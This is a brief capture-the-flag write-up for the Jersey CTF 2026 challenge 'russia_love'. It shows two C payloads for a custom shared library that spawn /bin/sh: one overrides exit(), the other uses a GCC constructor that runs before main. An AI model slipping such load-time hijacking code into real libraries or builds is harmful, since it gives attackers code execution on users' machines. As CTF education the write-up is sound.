# Jersey CTF 2026 - russia_love
The challenge allows me to create a custom shared library then link it with `test.c` when compiling it

- `test.c` is supposed to be like this:
```c
#include <stdio.h>
#include <stdlib.h>

int main() {
	exit(1);
	fflush(0);
}

```
There are 2 ways to exploit this challenge, the first way is to overwrite the actuall `exit()` function with `win()` so the binary actually executes our win and pops the shell
```c
load = b"""
#include <stdlib.h>

void exit(int a) {
    system("/bin/sh");
}
"""
```
The second method is write our `win()` as a `GCC extension` so when the custom library is loaded, it automatically run as a constructor, executing our `win()` before calling `main()`:
```c
load =b"""
#include <stdlib.h>

void __attribute__((constructor)) win(){
    system("/bin/sh");    
}
"""
```
> A constructor is the code that runs automatically to initialize something at the startup of the program